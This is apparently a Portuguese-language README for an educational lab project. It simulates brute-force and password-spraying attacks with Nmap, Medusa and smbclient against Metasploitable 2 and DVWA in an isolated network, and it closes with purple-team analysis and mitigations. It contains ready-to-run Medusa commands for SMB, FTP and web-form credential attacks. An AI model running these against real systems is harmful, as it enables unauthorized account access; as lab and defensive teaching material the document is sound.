# Simulação de Ataques de Força Bruta com Kali Linux e Medusa (Visão Purple Team)

Projeto prático desenvolvido para o desafio de cibersegurança da DIO, simulando ataques controlados de força bruta e *password spraying* em ambiente isolado (Metasploitable 2 / DVWA), com foco no protocolo **SMB**, validação via `smbclient` e medidas defensivas de mitigação.

> **Aviso Ético:** Todos os testes e comandos documentados aqui destinam-se exclusivamente a laboratórios locais isolados (rede *Host-Only*), com fins estritamente educacionais.

## Estrutura do Repositório
- `wordlists/`: Listas enxutas de usuários e senhas para simulação controlada.
- `scripts/`: Espaço reservado para automações de reconhecimento (ex.: `run_recon.sh`).
- `images/`: Capturas de tela das execuções e validações.

## Metodologia e Comandos

### 1. Reconhecimento (Nmap)
```bash
nmap -sV -p 21,80,139,445 <IP_ALVO>
```

### 2. Força Bruta Paralela em SMB (Medusa)
```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -t 4
```

### 3. Validação de Acesso (smbclient)
```bash
smbclient -L //<IP_ALVO>/ -U <USUARIO>%<SENHA>
smbclient //<IP_ALVO>/<COMPARTILHAMENTO> -U <USUARIO>%<SENHA> -c "ls"
```

### 4. Cenários Complementares (FTP e Web/DVWA)
- **FTP (porta 21):** `medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4`
- **Web Form (DVWA):** `medusa -h <IP_ALVO> -u admin -P wordlists/passwords.txt -M web-form -m FORM:"dvwa/login.php^POST^username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed"`

## Análise Crítica e Visão Defensiva (Purple Team)
- **IA, MFA e ferramentas clássicas:** A IA acelera análise de logs e triagem, mas execução de rede, *rate limiting* e parsing de protocolos continuam determinísticos. Com MFA forte (FIDO2/WebAuthn), força bruta direta perde eficácia, deslocando o risco para *session hijacking* e falhas de *fallback*.
- **Limitações em Web moderna:** SPAs, tokens CSRF, WAF e CAPTCHAs dificultam automações simples de formulário.
- **Prevenção de falsos-positivos:** Sempre validar credenciais manualmente fora do scanner (ex.: `smbclient`) e distinguir `NT_STATUS_LOGON_FAILURE` de `NT_STATUS_ACCOUNT_LOCKED` ou *timeout*.

## Medidas de Mitigação
| Serviço | Vulnerabilidade | Mitigação Recomendada |
| :--- | :--- | :--- |
| **SMB** | Senhas fracas, SMBv1, enumeração anônima | Desativar SMBv1, exigir assinatura SMB, aplicar *Account Lockout Policy* e monitorar falhas (`Event ID 4625` / SIEM). |
| **FTP** | Credenciais em texto claro | Migrar para **SFTP** (SSH com chave pública) e usar **Fail2ban**. |
| **Web (DVWA)** | Ausência de *rate limiting* e MFA | Aplicar *rate limiting* (Nginx/WAF), **MFA**, bloqueio temporário e hash forte (`Argon2`/`bcrypt`). |
